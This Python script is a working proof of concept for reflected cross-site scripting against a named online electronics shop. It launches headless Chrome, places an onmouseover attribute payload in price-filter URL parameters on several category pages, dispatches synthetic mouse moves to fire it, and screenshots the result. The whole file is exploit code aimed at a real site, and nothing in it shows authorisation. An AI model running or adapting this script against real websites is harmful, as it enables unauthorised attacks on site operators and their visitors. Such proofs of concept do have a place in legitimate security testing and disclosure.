#!/usr/bin/env python3
"""Same trusted-mouse proof, but on a category page whose price filter has values.

On /katalog/manufacturers/cooyee the export_84 filter has slmin=0 slmax=0, so its
inputs collapse to 0x0 and can never receive a pointer event. This walks a few
category pages, reports whether the injected field is actually rendered, and
only then dispatches the mouse move.
"""
import base64
import json
import subprocess
import sys
import time
import urllib.request

from websocket import create_connection

PAGES = [
    ("/cables", "extra_fields_sl[export_43][min]", "ch_slider_from_export_43"),
    ("/cables", "extra_fields_sl[export_43][max]", "ch_slider_to_export_43"),
    ("/power-banks", "extra_fields_sl[export_4][max]", "ch_slider_to_export_4"),
    ("/katalog/manufacturers/cooyee", "extra_fields_sl[export_84][max]", "ch_slider_to_export_84"),
]
BASE = "https://wondertech.ua"
PORT = 9222
PROFILE = "/tmp/cdp_xss_profile2"
PAYLOAD = '11/2011"onmouseover=document.body.dataset.pwned=1 x="'


def start_chrome():
    subprocess.call(["rm", "-rf", PROFILE])
    return subprocess.Popen(
        ["google-chrome", "--headless=new", "--no-sandbox", "--disable-gpu",
         "--disable-dev-shm-usage", "--no-first-run", "--no-default-browser-check",
         "--remote-debugging-port=%d" % PORT, "--remote-allow-origins=*",
         "--user-data-dir=" + PROFILE, "--window-size=1440,1000", "about:blank"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def target_ws():
    for _ in range(40):
        try:
            with urllib.request.urlopen("http://127.0.0.1:%d/json" % PORT, timeout=2) as r:
                for t in json.load(r):
                    if t.get("type") == "page" and t.get("webSocketDebuggerUrl"):
                        return t["webSocketDebuggerUrl"]
        except Exception:
            pass
        time.sleep(0.5)
    return None


class Cdp:
    def __init__(self, url):
        self.ws = create_connection(url, timeout=60)
        self.n = 0

    def cmd(self, method, params=None):
        self.n += 1
        mid = self.n
        self.ws.send(json.dumps({"id": mid, "method": method, "params": params or {}}))
        while True:
            msg = json.loads(self.ws.recv())
            if msg.get("id") == mid:
                if "error" in msg:
                    raise RuntimeError("%s -> %s" % (method, msg["error"]))
                return msg.get("result", {})

    def eval(self, expr):
        r = self.cmd("Runtime.evaluate", {"expression": expr, "returnByValue": True,
                                          "awaitPromise": True})
        return r.get("result", {}).get("value")


chrome = start_chrome()
success = None
try:
    ws_url = target_ws()
    if not ws_url:
        print("FAIL: devtools endpoint never came up")
        sys.exit(2)
    c = Cdp(ws_url)
    c.cmd("Page.enable")
    c.cmd("Runtime.enable")

    for path, param, eid in PAGES:
        url = "%s%s?%s=%s" % (BASE, path, param, PAYLOAD)
        c.cmd("Page.navigate", {"url": url})
        for _ in range(60):
            if c.eval("document.readyState") in ("interactive", "complete"):
                break
            time.sleep(0.5)
        time.sleep(2.0)
        print("\n=== %s  [%s]" % (path, param))
        info = c.eval(
            "(function(){var e=document.getElementById('%s');if(!e)return 'MISSING';"
            "var cs=getComputedStyle(e);var r=e.getBoundingClientRect();"
            "return JSON.stringify({attrs:e.outerHTML.slice(0,200),"
            "display:cs.display,visibility:cs.visibility,opacity:cs.opacity,"
            "w:Math.round(r.width),h:Math.round(r.height),"
            "x:Math.round(r.x),y:Math.round(r.y)});})()" % eid)
        print("  %s" % info)
        if not info or info == "MISSING":
            continue
        d = json.loads(info)
        if d["w"] < 5 or d["h"] < 5:
            print("  -> collapsed: no pointer target, skipping")
            continue
        c.eval("(function(){var e=document.getElementById('%s');"
               "e.scrollIntoView({block:'center'});})()" % eid)
        time.sleep(0.6)
        box = json.loads(c.eval(
            "(function(){var e=document.getElementById('%s');var r=e.getBoundingClientRect();"
            "return JSON.stringify({x:Math.round(r.x+r.width/2),y:Math.round(r.y+r.height/2)});})()" % eid))
        c.cmd("Input.dispatchMouseEvent", {"type": "mouseMoved", "x": box["x"] - 30,
                                          "y": box["y"] - 15, "button": "none"})
        time.sleep(0.2)
        c.cmd("Input.dispatchMouseEvent", {"type": "mouseMoved", "x": box["x"],
                                          "y": box["y"], "button": "none"})
        time.sleep(1.0)
        marker = c.eval("document.body.dataset.pwned || null")
        print("  trusted mouse move at %s -> marker=%r" % (box, marker))
        if marker:
            shot = c.cmd("Page.captureScreenshot", {"format": "png"})
            data = base64.b64decode(shot["data"])
            open("/root/wt_cdp_xss.png", "wb").write(data)
            print("  screenshot: /root/wt_cdp_xss.png (%d bytes)" % len(data))
            success = (path, param, box)
            break
finally:
    chrome.terminate()
    try:
        chrome.wait(timeout=10)
    except Exception:
        chrome.kill()

if success:
    print("\n=> CONFIRMED on %s [%s]: handler executed from a trusted mouse move" % success[:2])
    sys.exit(0)
print("\n=> no page produced an executable, pointer-reachable sink")
sys.exit(1)
